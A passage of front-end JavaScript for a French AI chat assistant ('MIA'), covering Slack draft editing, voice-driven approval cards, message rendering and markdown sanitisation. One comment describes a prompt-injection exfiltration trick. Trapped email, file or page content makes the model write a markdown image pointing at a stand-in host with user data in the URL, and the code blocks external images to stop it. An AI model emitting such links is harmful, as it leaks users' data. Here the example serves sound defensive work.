        if (SLACK_MD_BLOCKS.has(tag)) { out += '\n' + slackMdInline(n).trim() + '\n'; return; }
        if (tag === 'code') { const c = n.textContent || ''; out += c.trim() === '' ? c : '`' + c.replace(/`/g, '') + '`'; return; }
        const inner = slackMdInline(n);
        if (tag === 'strong' || tag === 'b') { out += mailMdWrap(inner, '**'); return; }
        if (tag === 'em' || tag === 'i') { out += mailMdWrap(inner, '*'); return; }
        if (tag === 'del' || tag === 's' || tag === 'strike') { out += mailMdWrap(inner, '~~'); return; }
        if (tag === 'a') {
            const href = String(n.getAttribute('href') || '').trim();
            const label = inner.trim();
            if (!/^(https?:|mailto:)/i.test(href) || label === '') { out += inner; return; }
            out += label === href ? href : `[${label.replace(/[[\]]/g, '')}](${href})`;
            return;
        }
        out += inner;
    });
    return out;
}

function slackHtmlToMarkdown(root) {
    const blocks = [];
    let buf = '';
    const clean = txt => String(txt).split('\n').map(l => l.replace(/[ \t]+/g, ' ').trim()).join('\n')
        .replace(/\n{3,}/g, '\n\n').trim();
    const push = txt => { const c = clean(txt); if (c !== '') blocks.push(c); };
    const flush = () => { push(buf); buf = ''; };
    const walk = parent => {
        parent.childNodes.forEach(n => {
            if (n.nodeType === Node.ELEMENT_NODE) {
                const tag = n.tagName.toLowerCase();
                if (tag === 'ul' || tag === 'ol') {
                    flush();
                    let i = 1;
                    const items = Array.from(n.children)
                        .filter(li => li.tagName.toLowerCase() === 'li')
                        .map(li => slackMdInline(li).replace(/\s*\n\s*/g, ' ').trim())
                        .filter(Boolean)
                        .map(txt => (tag === 'ul' ? '- ' : (i++) + '. ') + txt);
                    if (items.length) blocks.push(items.join('\n'));
                    return;
                }
                if (tag === 'pre') {
                    flush();
                    const code = String(n.textContent || '').replace(/^\n+|\n+$/g, '');
                    if (code.trim() !== '') blocks.push('```\n' + code + '\n```');
                    return;
                }
                if (tag === 'blockquote') {
                    flush();
                    const lines = clean(slackMdInline(n)).split('\n').filter(l => l !== '');
                    if (lines.length) blocks.push(lines.map(l => '> ' + l).join('\n'));
                    return;
                }
                if (tag === 'div' && Array.from(n.children).some(c => SLACK_MD_BLOCKS.has(c.tagName.toLowerCase()))) {
                    flush();
                    walk(n);
                    return;
                }
                if (SLACK_MD_BLOCKS.has(tag)) {
                    flush();
                    push(slackMdInline(n));
                    return;
                }
                if (tag === 'br') { buf += '\n'; return; }
                const wrap = document.createElement('span');
                wrap.appendChild(n.cloneNode(true));
                buf += slackMdInline(wrap);
                return;
            }
            if (n.nodeType === Node.TEXT_NODE) {
                buf += n.nodeValue.replace(/\u00a0/g, ' ').replace(/\s*\n\s*/g, ' ');
            }
        });
    };
    walk(root);
    flush();
    return blocks.join('\n\n');
}

/**
 * Enregistre le texte modifié, SANS repeindre la carte (le curseur reste où
 * il est). true si l'état enregistré est celui qu'affiche la carte (rien à
 * faire, ou enregistrement réussi) ; false sinon — l'appelant ne publie
 * alors RIEN.
 */
async function flushSlackDraftEdits(card) {
    if (card.__saving) {
        const ok = await card.__saving;
        if (!ok) return false;
    }
    const body = card.querySelector('.slack-draft-body.mail-draft-editable');
    if (!body || !card.__bodyDirty) return true;
    const md = slackHtmlToMarkdown(body);
    const fichiers = slackDraftState(card).fichiers || [];
    if (md.trim() === '' && !fichiers.length) {
        setMailDraftStatus(card, t('Le message est vide.'));
        return false;
    }
    card.__bodyDirty = false; // une frappe PENDANT l'enregistrement le repasse à vrai
    card.__saving = saveSlackDraftText(card, md);
    try {
        return await card.__saving;
    } finally {
        card.__saving = null;
    }
}

async function saveSlackDraftText(card, md) {
    const before = String(slackDraftState(card).texte_md || '');
    const fd = new FormData();
    fd.append('action_id', card.dataset.actionId || '');
    fd.append('mode', 'edit');
    fd.append('texte', md);
    let data = null;
    try {
        const res = await fetchWithSessionGuard(`/chat/${convId()}/slack-draft/revise`, {
            method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd,
        });
        data = await res.json();
    } catch (err) {
        data = { error: t('Réseau indisponible — réessayez.') };
    }
    if (!(data && data.ok && data.preview && data.preview.slack)) {
        card.__bodyDirty = true;
        setMailDraftStatus(card, String((data && data.error) || t('Erreur inattendue.')));
        return false;
    }
    if (before !== '') card.__history.push(before);
    card.__preview = Object.assign({ id: card.dataset.actionId }, data.preview);
    setMailDraftStatus(card, '');
    const head = card.querySelector('.mail-draft-head');
    head?.querySelector('.mail-draft-version')?.remove();
    head?.insertAdjacentHTML('beforeend', mailDraftVersionHtml(slackDraftState(card)));
    // « Version précédente » apparaît, INSÉRÉ sans remplacer la rangée (un
    // bouton remplacé entre l'appui et le relâchement perdrait le clic).
    const discard = card.querySelector('.slack-draft-actions .mail-draft-discard');
    if (discard && card.__history.length && !card.querySelector('[data-act="undo"]')) {
        discard.insertAdjacentHTML('beforebegin',
            `<button type="button" class="drive-confirm-btn mail-draft-btn-ghost" data-act="undo">${MAIL_DRAFT_ICONS.undo} ${escHtml(t('Version précédente'))}</button>`);
    }
    return true;
}

/** Le focus QUITTE la carte : ce qui a été modifié est enregistré. */
function onSlackDraftCardFocusout(e) {
    const card = e.currentTarget;
    if (e.relatedTarget && card.contains(e.relatedTarget)) return;
    if (card.classList.contains('is-busy') || card.classList.contains('is-done') || card.classList.contains('is-cancelled')) return;
    flushSlackDraftEdits(card);
}

function onSlackDraftCardKeydown(e) {
    const card = e.currentTarget;
    if (card.classList.contains('is-busy')) return;
    if (e.target.classList.contains('mail-draft-instruction') && e.key === 'Enter') {
        e.preventDefault();
        runSlackDraftAct(card, 'apply', null);
        return;
    }
    // Ctrl/⌘ + Entrée : enregistrer — jamais publier (un message part pour de bon).
    if (e.key === 'Enter' && (e.ctrlKey || e.metaKey)) {
        e.preventDefault();
        flushSlackDraftEdits(card);
        return;
    }
    if (card.dataset.mode === 'improve' && e.key === 'Escape') {
        e.preventDefault();
        runSlackDraftAct(card, 'panel-close', null);
    }
}

function onSlackDraftCardClick(e) {
    const btn = e.target.closest('[data-act]');
    if (!btn) return;
    const card = e.currentTarget;
    if (card.classList.contains('is-busy') || btn.disabled) return;
    runSlackDraftAct(card, btn.dataset.act, btn);
}

/**
 * Toute issue passe d'abord par flushSlackDraftEdits (resolveDriveAction le
 * fait elle-même pour « Publier ») : ce qui part, est amélioré ou remplacé
 * est TOUJOURS la version affichée.
 */
async function runSlackDraftAct(card, act, btn) {
    if (card.__acting) return 'busy';
    card.__acting = true;
    try {
        if (act === 'cancel') return await resolveDriveAction(card, 'cancel');
        if (act === 'approve') return await resolveDriveAction(card, 'approve');
        if (!(await flushSlackDraftEdits(card))) return 'refused';
        switch (act) {
            case 'improve':     paintSlackDraftCard(card, card.dataset.mode === 'improve' ? 'preview' : 'improve'); return 'panel';
            case 'panel-close': paintSlackDraftCard(card, 'preview'); return 'closed';
            case 'preset':      return await reviseSlackDraft(card, 'improve', { preset: (btn && btn.dataset.preset) || '' });
            case 'apply': {
                const input = card.querySelector('.mail-draft-instruction');
                const instruction = (input?.value || '').trim();
                if (instruction === '') { input?.focus(); return 'none'; }
                return await reviseSlackDraft(card, 'improve', { instruction: instruction.slice(0, 500) });
            }
            case 'undo': {
                const prev = card.__history.pop();
                if (prev === undefined) return 'none';
                return await reviseSlackDraft(card, 'edit', { texte: prev, restore: true });
            }
            default: return 'none';
        }
    } finally {
        card.__acting = false;
    }
}

/**
 * Révision qui REMPLACE l'affichage (amélioration par MIA, version
 * précédente) : enregistrée côté serveur puis repeinte depuis sa réponse.
 * Rend 'revised' ou 'error' (la raison est dans la carte).
 */
async function reviseSlackDraft(card, mode, extra) {
    const before = String(slackDraftState(card).texte_md || '');
    paintSlackDraftCard(card, 'preview', { busy: mode === 'improve' ? t('MIA réécrit le message…') : t('Enregistrement…') });

    const fd = new FormData();
    fd.append('action_id', card.dataset.actionId || '');
    fd.append('mode', mode);
    if (typeof extra.texte === 'string') fd.append('texte', extra.texte);
    if (extra.preset)      fd.append('preset', extra.preset);
    if (extra.instruction) fd.append('instruction', extra.instruction);
    if (extra.restore)     fd.append('restore', '1');

    let data = null;
    try {
        const res = await fetchWithSessionGuard(`/chat/${convId()}/slack-draft/revise`, {
            method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd,
        });
        data = await res.json();
    } catch (err) {
        data = { error: t('Réseau indisponible — réessayez.') };
    }

    if (data && data.ok && data.preview && data.preview.slack) {
        if (!extra.restore && before !== '') card.__history.push(before);
        card.__preview = Object.assign({ id: card.dataset.actionId }, data.preview);
        paintSlackDraftCard(card, 'preview');
        if (data.conversation_credits_total !== undefined) {
            applyConversationCreditsTotal(data.conversation_credits_total);
            applyQuotaStatus(data.quota_status || null);
        }
        return 'revised';
    }
    if (extra.restore) card.__history.push(extra.texte);
    if (data && handleQuotaExceededPayload(data)) {
        paintSlackDraftCard(card, 'preview', { error: String(data.error || t('Quota mensuel atteint : l\'amélioration par MIA est indisponible, la modification à la main reste possible.')) });
        return 'error';
    }
    paintSlackDraftCard(card, mode === 'improve' ? 'improve' : 'preview', { error: String((data && data.error) || t('Erreur inattendue.')) });
    if (extra.instruction) {
        const input = card.querySelector('.mail-draft-instruction');
        if (input) input.value = extra.instruction;
    }
    return 'error';
}

// =========================================================
// CARTES EN ATTENTE, À LA VOIX (conversation vocale)
// =========================================================
// En conversation vocale, les boutons d'une carte se DISENT : « approuve »,
// « annule », « envoie-le », « plus court », « confirme »… La reconnaissance
// vit dans voice-commands.js (pure, testée sous node) ; ici, seulement ce que
// la carte sait d'elle-même, et l'exécution — qui passe par les MÊMES
// fonctions que le clic (resolveDriveAction, runMailDraftAct) : ni second
// chemin d'exécution, ni second jeu de contrôles. Le serveur re-vérifie tout
// au moment T, comme pour un clic.
//
// La voix agit sur la carte en attente la PLUS RÉCENTE de la conversation
// affichée (« approuve tout » / « annule tout » : toutes les cartes
// d'approbation — jamais un email, qui se relit un par un).

/** Cartes encore en attente dans la conversation affichée, dans l'ordre du fil. */
function pendingActionCards() {
    return Array.from(document.querySelectorAll('#chatMessages .drive-confirm-card')).filter(card =>
        !card.classList.contains('is-done') && !card.classList.contains('is-cancelled')
        && !card.classList.contains('is-failed') && !card.classList.contains('is-busy')
        && !!card.querySelector('.drive-confirm-actions .drive-confirm-btn:not(:disabled)'));
}

/** Ce que la reconnaissance a besoin de savoir d'une carte (cf. MiaVoiceCommands.cardCommand). */
function voiceCardContext(card) {
    if (card.classList.contains('mail-draft-card')) {
        const m = (card.__preview && card.__preview.mail) || {};
        const fields = mailDraftFields(card);
        return {
            kind: 'mail',
            mode: String(card.dataset.mode || 'preview'),
            recipients: fields.destinataire + ' ' + fields.cc,
            presets: (m.presets || []).map(pr => String(pr.key)),
            canUndo: (card.__history || []).length > 0,
        };
    }
    return { kind: 'approval', title: String(card.querySelector('.drive-confirm-title')?.textContent || '') };
}

/** Annonce d'une issue d'exécution (clés de ChatController::VOICE_CUES). */
function voiceCueForOutcome(outcome, done) {
    if (outcome === 'executed') return done;
    if (outcome === 'started') return 'vc_started';
    if (outcome === 'cancelled') return 'vc_cancelled';
    return 'vc_failed';
}

/**
 * Exécute l'ordre vocal `cmd` sur la carte. `say(cue)` annonce une étape
 * pendant l'attente (« Je réécris le message »). Rend les annonces à dire à
 * la fin, dans l'ordre.
 */
async function runVoiceCardCommand(card, cmd, say) {
    try { card.scrollIntoView({ block: 'nearest', behavior: 'smooth' }); } catch (_) {}

    if (!card.classList.contains('mail-draft-card')) {
        if (cmd.act === 'reask') return ['vc_say_approve'];
        // Seuls ces deux ordres décident d'une carte : tout autre (« lis-le »,
        // traité par la conversation) ne doit jamais passer pour un refus.
        if (cmd.act !== 'approve' && cmd.act !== 'cancel') return [];
        const decision = cmd.act === 'approve' ? 'approve' : 'cancel';
        const cards = cmd.all
            ? pendingActionCards().filter(c => !c.classList.contains('mail-draft-card'))
            : [card];
        let cue = 'vc_failed';
        let failed = false;
        for (const target of cards) {
            const outcome = await resolveDriveAction(target, decision);
            const one = voiceCueForOutcome(outcome, 'vc_done');
            if (one === 'vc_failed') failed = true;
            else cue = one;
        }
        const cues = [failed ? 'vc_failed' : cue];
        // Une autre carte attend encore : la dire, sinon elle passe inaperçue.
        if (!failed && pendingActionCards().length > 0) cues.push('vc_more');
        return cues;
    }

    switch (cmd.act) {
        case 'send': {
            const outcome = await runMailDraftAct(card, 'send', null);
            if (outcome === 'confirm') return ['vc_send_confirm'];
            return [outcome === 'unavailable' ? 'vc_send_unavailable' : 'vc_failed'];
        }
        case 'confirm':
            return [voiceCueForOutcome(await runMailDraftAct(card, 'send-confirm', null), 'vc_sent')];
        case 'reask':
            return ['vc_send_confirm'];
        case 'back':
            await runMailDraftAct(card, 'send-cancel', null);
            return ['vc_not_sent'];
        case 'draft':
            return [voiceCueForOutcome(await runMailDraftAct(card, 'approve', null), 'vc_draft')];
        case 'discard':
            return [voiceCueForOutcome(await runMailDraftAct(card, 'cancel', null), 'vc_cancelled')];
        case 'improve':
            // Panneau déjà ouvert : le clic le refermerait — à la voix, « améliore »
            // redemande simplement quoi changer.
            if (card.dataset.mode !== 'improve') await runMailDraftAct(card, 'improve', null);
            return ['vc_improve_ask'];
        case 'close':
            await runMailDraftAct(card, 'panel-close', null);
            return ['vc_ok'];
        case 'preset':
        case 'instruct': {
            say('vc_improving');
            const outcome = cmd.act === 'preset'
                ? await runMailDraftAct(card, 'preset', null, { preset: cmd.preset })
                : await runMailDraftAct(card, 'instruct', null, { instruction: cmd.instruction });
            return [outcome === 'revised' ? 'vc_improved' : 'vc_failed'];
        }
        case 'undo':
            return [(await runMailDraftAct(card, 'undo', null)) === 'revised' ? 'vc_restored' : 'vc_failed'];
        default:
            return [];
    }
}

/**
 * Re-affiche les cartes d'approbation encore en attente : au chargement
 * (window.DRIVE_PENDING_ACTIONS) et au changement de conversation (liste
 * rendue par /chat/{id}/json — sans elle, une carte disparaissait jusqu'au
 * rechargement de la page).
 */
function renderPendingDriveActions(list) {
    const pending = Array.isArray(list) ? list : (window.DRIVE_PENDING_ACTIONS || []);
    const wrap = document.getElementById('chatMessages');
    if (!pending.length || !wrap) return;
    pending.forEach(p => {
        // Sous la réponse qui l'a proposée quand elle est à l'écran (comme en
        // direct), sinon en fin de fil (action d'avant le rattachement,
        // réponse supprimée par une régénération).
        const owner = p.message_id
            ? wrap.querySelector(`.message[data-message-id="${Number(p.message_id)}"] .msg-body`)
            : null;
        if (owner) {
            renderDriveConfirmCard(owner, Object.assign({ id: p.id }, p.preview || {}));
            return;
        }
        const msg = document.createElement('div');
        msg.className = 'message message-assistant drive-confirm-standalone';
        const body = document.createElement('div');
        body.className = 'msg-body';
        msg.appendChild(body);
        wrap.appendChild(msg);
        renderDriveConfirmCard(body, Object.assign({ id: p.id }, p.preview || {}));
    });
    syncDriveBatchBar();
}

function appendMessage(role, text, files = [], streaming = false, options = {}) {
    const wrap = document.getElementById('chatMessages');

    // Retire l'écran de bienvenue si présent (et le layout accueil centré)
    const welcome = wrap.querySelector('.chat-welcome');
    if (welcome) welcome.remove();
    document.querySelector('.chat-main')?.classList.remove('is-home');
    // La suggestion de suite visait la réponse d'avant : un nouveau message
    // l'efface (syncComposerSuggestion la recalcule aux fins de réponse).
    window.MiaComposerHints?.setSuggestion?.(null);

    // Affiche la toolbar
    document.getElementById('chatToolbar')?.style.setProperty('display', '');

    const div = document.createElement('div');
    div.className = `message message-${role}`;

    const avatar = document.createElement('div');
    if (role === 'assistant') {
        avatar.className = 'msg-avatar assistant-avatar';
        const profileSel = document.getElementById('profileSelect');
        const selOpt = profileSel?.options[profileSel.selectedIndex];
        // basename : aligné sur l'identité du composer (assistantIdentityAvatar) et le rendu PHP
        const avatarFile = String(selOpt?.dataset?.avatar || window.ACTIVE_PROFILE_AVATAR || '').split('/').pop();
        const avatarSrc = avatarFile
            ? '/assets/img/profils/' + avatarFile
            : (window.LOGO_URL || '/assets/img/logo.png');
        avatar.innerHTML = `<img src="${avatarSrc}" alt="assistant" style="width:50px;height:50px;border-radius:50%;object-fit:cover">`;
    } else {
        if (window.USER_AVATAR_URL) {
            avatar.className = 'msg-avatar user-avatar';
            avatar.innerHTML = `<img src="${window.USER_AVATAR_URL}" alt="" style="width:32px;height:32px;border-radius:50%;object-fit:cover">`;
        } else {
            avatar.className = 'msg-avatar user-avatar-fallback';
            avatar.textContent = '?';
        }
    }

    const body = document.createElement('div');
    body.className = 'msg-body';

    const messageId = options?.messageId || null;
    if (messageId) div.dataset.messageId = String(messageId);
    let hasRichAttachment = false;

    // Carte de réalisation d'une « Version soignée » (NativeDeckRun) : HTML
    // rendu par le serveur, le même gabarit que message.php. Comme une
    // création, elle porte ses propres actions (Arrêter, Télécharger).
    if (role === 'assistant' && options?.runHtml) {
        hasRichAttachment = true;
        body.insertAdjacentHTML('beforeend', String(options.runHtml));
    }

    // Affichage des fichiers joints
    files.forEach(f => {
        if (f.previewUrl) {
            const w = document.createElement('div');
            w.className = 'msg-image-wrap';
            w.innerHTML = `<img src="${escHtml(f.previewUrl)}" alt="${escHtml(f.name)}" class="msg-image"><div class="msg-image-name">${escHtml(f.name)}</div>`;
            body.appendChild(w);
        } else if (role === 'assistant' && f.type === 'html_page') {
            hasRichAttachment = true;
            body.insertAdjacentHTML('beforeend', buildHtmlCard(messageId, Math.max(0, String(text || '').length)));
        } else if (role === 'assistant' && f.type === 'map_route') {
            hasRichAttachment = true;
            let mapSpec = null;
            try { mapSpec = JSON.parse(String(text || '')); } catch (_) {}
            body.insertAdjacentHTML('beforeend', buildMapCard(messageId, mapSpec));
        } else if (role === 'assistant' && f.type === 'slide_deck') {
            hasRichAttachment = true;
            let deckSpec = null;
            try { deckSpec = JSON.parse(String(text || '')); } catch (_) {}
            body.insertAdjacentHTML('beforeend', buildDeckCard(messageId, deckSpec));
        } else if (role === 'assistant' && f.type === 'video_file') {
            hasRichAttachment = true;
            const videoUrl = f.path || '';
            const videoFilename = f.name || (videoUrl ? videoUrl.split('/').pop() : 'video.mp4');
            body.insertAdjacentHTML('beforeend', buildVideoCard(messageId, videoUrl, t('Vidéo MP4'), videoFilename));
        } else {
            const fileEl = document.createElement('div');
            fileEl.className = 'msg-file';
            fileEl.innerHTML = `<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/></svg> ${escHtml(f.name)}`;
            body.appendChild(fileEl);
        }
    });

    const content = document.createElement('div');
    content.className = `msg-content${streaming ? ' streaming' : ''}`;
    content.dataset.raw = text;
    if (messageId) content.dataset.messageId = String(messageId);
    // Sources web de la réponse (agent_json.web, historique JSON) : lues par
    // le rendu, la bulle des numéros et la mise à jour des icônes.
    if (role === 'assistant' && options?.web && typeof options.web === 'object') {
        content.dataset.web = JSON.stringify(options.web);
    }

    if (role === 'assistant') {
        if (streaming) {
            content.appendChild(buildStreamPhaseEl('analyzing'));
        }

        const md = document.createElement('span');
        md.className = 'md-render';
        // Rattaché AVANT le rendu : la finition (bloc Google des sources,
        // boutons « Copier » des blocs de code) cherche dans .msg-content.
        content.appendChild(md);
        if (text && !streaming && !hasRichAttachment) {
            if (looksLikeErrorMessage(text)) {
                // Erreur API persistée → bloc d'erreur élégant (cohérent avec le live).
                md.innerHTML = buildErrorBlockHtml(errorPayloadFromText(text));
                content.dataset.errorBlock = '1';
            } else {
                md.innerHTML = renderAssistantMarkdown(text, webOfContent(content));
                hydrateGeneratedFiles(md);
                initCodeCopyBtns(content);
            }
        }

        // Boutons d'action — adaptés au contenu (image vs texte) dès le rendu.
        // Sinon un message image chargé depuis l'historique (navigation SPA)
        // affiche les boutons texte (Export PDF/Word) jusqu'au rechargement
        // complet de la page (rendu serveur).
        const actions = document.createElement('div');
        actions.className = 'msg-actions';
        const actionsRaw = streaming ? '' : (text || '');
        actions.innerHTML = buildAssistantActionsHtml(actionsRaw);
        actions.dataset.imageOnly = isImageOnlyText(actionsRaw) ? '1' : '0';
        if (!hasRichAttachment || streaming) {
            body.appendChild(content);
        }
        // Une création (deck, page web, carte, vidéo) porte ses propres actions
        // sur sa carte. Copier/Regénérer/Exporter travailleraient ici sur la
        // spec JSON du message : sans objet, et trompeur.
        if (!hasRichAttachment || streaming) {
            body.appendChild(actions);
        }
        // Trace des actions effectuées avant la réponse (historique JSON) —
        // renderActionTrace la pose en tête de bulle, comme au live.
        if (Array.isArray(options?.actions) && options.actions.length) {
            renderActionTrace(body, options.actions);
        }
        if (options?.plan && Array.isArray(options.plan.etapes)) {
            renderPlanCard(body, options.plan);
        }
        if (options?.suite) div.dataset.suite = String(options.suite);
        // Offre « Version rapide / soignée » : genre du fichier (PolishOffer).
        // NOTE SYNCHRONISATION : templates/partials/message.php pose le même attribut.
        if (options?.offer) div.dataset.polishOffer = String(options.offer);
        // Suggestion de suite déjà calculée ('' = aucune suite) : relue par
        // syncComposerSuggestion() sans nouvel appel. Même attribut que message.php.
        if (typeof options?.suggestion === 'string') div.dataset.suggestion = options.suggestion;
    } else {
        content.textContent = text;
        body.appendChild(content);
        // Bouton « Copier » sous le message utilisateur — révélé au clic sur
        // le texte (classe show-actions sur .message, cf. délégation plus bas).
        if (text) {
            const userActions = document.createElement('div');
            userActions.className = 'msg-actions msg-actions-user';
            userActions.innerHTML = buildUserActionsHtml();
            body.appendChild(userActions);
        }
    }

    div.appendChild(avatar);
    div.appendChild(body);
    wrap.appendChild(div);
    if (options?.runHtml) window.MiaNativeRun?.hydrate(div);
    // Tables de travail établies par cette réponse : une ligne discrète avec
    // un bouton « Voir » (jamais la grille), rendue par le serveur — le même
    // gabarit que message.php (work-table-line.php).
    if (role === 'assistant' && options?.tablesHtml) window.MiaTables?.place(div, options.tablesHtml);

    // Badge LLM (provider + modèle [+ crédits]) sous bulle assistant si fourni
    if (role === 'assistant' && options?.llmBadge) {
        applyLlmBadge(div, options.llmBadge, options.creditsUsed || 0, options.responseMs || 0);
    }

    scrollBottom(true);
    updateTopToolbarMeta({ historyCount: wrap.querySelectorAll('.message').length });
    // Un message de plus : les choix d'une réponse précédente ne sont plus à prendre.
    syncChoicePrompts();

    return content;
}

let followBottom = true;
const FOLLOW_BOTTOM_THRESHOLD = 80;
const resumeFollowBtn = document.getElementById('resumeFollowBtn');

function isNearBottom() {
    if (!chatMsgs) return true;
    return chatMsgs.scrollHeight - chatMsgs.scrollTop - chatMsgs.clientHeight <= FOLLOW_BOTTOM_THRESHOLD;
}

function isStreamingActive() {
    const cid = String(visibleConvId || convId() || '');
    const stream = cid ? activeStreams.get(cid) : null;
    if (stream && !stream.done) return true;
    return !!chatMsgs?.querySelector('.msg-content.streaming');
}

function updateResumeFollowBtn() {
    if (!resumeFollowBtn) return;
    const show = isStreamingActive() && !followBottom;
    resumeFollowBtn.hidden = !show;
}

if (chatMsgs) {
    chatMsgs.addEventListener('scroll', () => {
        followBottom = isNearBottom();
        updateResumeFollowBtn();
    }, { passive: true });
}

if (resumeFollowBtn) {
    resumeFollowBtn.addEventListener('click', () => {
        scrollBottom(true);
        updateResumeFollowBtn();
    });
}

function scrollBottom(force = false) {
    if (!chatMsgs) return;
    if (force) followBottom = true;
    if (followBottom) {
        chatMsgs.scrollTop = chatMsgs.scrollHeight;
    }
    updateResumeFollowBtn();
}

/**
 * Suit le texte qui s'écrit : le fil GLISSE vers le bas au lieu de sauter d'une
 * ligne à chaque retour à la ligne. Rend true tant qu'il reste du chemin. Pas
 * de `scroll-behavior: smooth` ici (la règle de .chat-messages) : relancée à
 * chaque image, son animation ne se terminerait jamais. L'écart reste sous
 * FOLLOW_BOTTOM_THRESHOLD, sinon le fil se croirait abandonné par l'utilisateur.
 */
function glideToBottom(dt) {
    if (!chatMsgs || !followBottom) return false;
    const bottom = chatMsgs.scrollHeight - chatMsgs.clientHeight;
    const gap = bottom - chatMsgs.scrollTop;
    if (gap <= 0.5) return false;
    const step = Math.max(gap * (1 - Math.exp(-dt / 80)), 0.6);
    const top = Math.max(chatMsgs.scrollTop + step, bottom - FOLLOW_BOTTOM_THRESHOLD + 20);
    chatMsgs.scrollTo({ top: top, behavior: 'instant' });
    return true;
}

/**
 * Le texte de la bulle a changé (data-raw). L'écriture elle-même — lettre à
 * lettre, au rythme du modèle — vit dans stream-render.js ; `instant` montre
 * d'un coup ce qui est déjà là (retour sur une conversation en cours).
 */
function scheduleStreamingMarkdownRender(contentEl, options = {}) {
    if (!contentEl) return;
    window.MiaStream.feed(contentEl, contentEl.dataset.raw || '', options);
}

window.MiaStream.configure({
    render: (text) => renderMarkdown(text, { withCodeActions: false }),
    follow: glideToBottom,
});

// ---- Markdown ----
/**
 * Ressources d'un AUTRE site dans une réponse : bloquées jusqu'au clic.
 *
 * Une image se charge seule à l'affichage — sans un clic, l'adresse part vers
 * le site qui l'héberge. C'est le canal d'exfiltration idéal pour un contenu
 * piégé (email, fichier, page lus par un connecteur) qui ferait écrire au
 * modèle « ![](https://tiers.exemple/?d=<données de l'utilisateur>) ». Les
 * images de MIA (même origine, data:) passent ; les autres deviennent un
 * bouton « Afficher » qui nomme le site. Une image affichée est retenue pour
 * la page : le rendu suivant (flux en cours, changement de fil) la garde.
 *
 * Pas de Content-Security-Policy `img-src` sur la page, volontairement : les
 * tuiles des cartes (Leaflet), les favicons des sources citées et les images
 * qu'un utilisateur choisit d'afficher sont des ressources tierces légitimes ;
 * une politique stricte les casserait, une politique large ne protégerait rien.
 */
/**
 * Fuseau IANA du navigateur (« Europe/Paris »), envoyé avec chaque message :
 * le serveur tourne en UTC, l'heure de l'utilisateur situe « ce soir » ou
 * « demain matin ». Chaîne vide si le navigateur ne le dit pas.
 */
function clientTimeZone() {
    try {
        return Intl.DateTimeFormat().resolvedOptions().timeZone || '';
    } catch (_) {
        return '';
    }
}

const allowedExternalImages = new Set();

function isSameOriginResource(url) {
    const value = String(url || '').trim();
    if (value === '' || /^data:image\//i.test(value)) return true;
    // « //hote/x.png » est une adresse EXTERNE (relative au protocole).
    if (value.startsWith('/') && !value.startsWith('//')) return true;
    try {
        return new URL(value, window.location.href).origin === window.location.origin;
    } catch (e) {
        return false;
    }
}

function externalImagePlaceholder(src, alt) {
    let site = src;
    try { site = new URL(src, window.location.href).hostname || src; } catch (e) { /* adresse illisible */ }
    const holder = document.createElement('span');
    holder.className = 'ext-img';
    holder.dataset.src = src;
    if (alt) holder.dataset.alt = alt;
    const btn = document.createElement('button');
    btn.type = 'button';
    btn.className = 'ext-img-load';
    btn.title = t('Image hébergée par un autre site : l’afficher lui signale votre visite. Affichez-la seulement si vous faites confiance à sa source.');
    btn.innerHTML = '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" aria-hidden="true"><rect x="3" y="3" width="18" height="18" rx="2"/><circle cx="8.5" cy="8.5" r="1.5"/><path d="M21 15l-5-5L5 21"/></svg>';
    const label = document.createElement('span');
    label.className = 'ext-img-label';
    label.textContent = t('Image externe · {site}', { site });
    const action = document.createElement('span');
    action.className = 'ext-img-action';
    action.textContent = t('Afficher');
    btn.append(label, action);
    holder.appendChild(btn);
    return holder;
}

// Afficher une image externe : décision de l'utilisateur, retenue pour la page.
document.addEventListener('click', (e) => {
    const btn = e.target.closest ? e.target.closest('.ext-img-load') : null;
    if (!btn) return;
    const holder = btn.closest('.ext-img');
    const src = holder ? (holder.dataset.src || '') : '';
    if (!src) return;
    e.preventDefault();
    allowedExternalImages.add(src);
    const img = document.createElement('img');
    img.src = src;
    img.alt = holder.dataset.alt || '';
    img.referrerPolicy = 'no-referrer';
    img.loading = 'lazy';
    holder.replaceWith(img);
});

function sanitizeRenderedMarkdownHtml(html) {
    if (!html) return '';

    const template = document.createElement('template');
    template.innerHTML = String(html);

    template.content.querySelectorAll(
        'script,style,iframe,frame,frameset,object,embed,link,meta[http-equiv],base'
    ).forEach((el) => el.remove());

    template.content.querySelectorAll('*').forEach((el) => {
        const tag = el.tagName.toLowerCase();

        Array.from(el.attributes).forEach((attr) => {
            const name = attr.name.toLowerCase();
            const value = String(attr.value || '').trim();

            if (name.startsWith('on') || name === 'style' || name === 'srcdoc') {
                el.removeAttribute(attr.name);
                return;
            }

            if (name === 'href' || name === 'src' || name === 'xlink:href' || name === 'formaction' || name === 'action') {
                if (/^\s*javascript:/i.test(value) || /^\s*data:text\/html/i.test(value)) {
                    el.removeAttribute(attr.name);
                    return;
                }
            }

            // Tout ce qui se charge SEUL depuis un autre site (hors image,
            // traitée plus bas avec son bouton) : vidéo, son, affiche, fond,
            // image SVG. Un lien, lui, attend un clic.
            const autoLoads = name === 'poster' || name === 'background'
                || (name === 'src' && tag !== 'img')
                || ((name === 'href' || name === 'xlink:href') && (tag === 'image' || tag === 'use' || tag === 'feimage'));
            if (autoLoads && !isSameOriginResource(value)) {
                el.removeAttribute(attr.name);
            }
        });

        if (tag === 'a') {
            const href = String(el.getAttribute('href') || '').trim();
            if (href !== '' && !/^(https?:|mailto:|tel:|\/|#)/i.test(href)) {
                el.removeAttribute('href');
            }
            const target = String(el.getAttribute('target') || '').toLowerCase();
            if (target === '_blank') {
                const rel = new Set(
                    String(el.getAttribute('rel') || '')
                        .split(/\s+/)
                        .map((v) => v.trim().toLowerCase())
                        .filter(Boolean)
                );
                rel.add('noopener');
                rel.add('noreferrer');
                el.setAttribute('rel', Array.from(rel).join(' '));
            }
        }

        if (tag === 'img') {
            const src = String(el.getAttribute('src') || '').trim();
            if (src !== '' && !/^(https?:|data:image\/|\/)/i.test(src)) {
                el.removeAttribute('src');
            }
            el.removeAttribute('srcset');
            el.removeAttribute('sizes');
            if (src !== '' && el.hasAttribute('src') && !isSameOriginResource(src)) {
                if (allowedExternalImages.has(src)) {
                    el.setAttribute('referrerpolicy', 'no-referrer');
                } else {
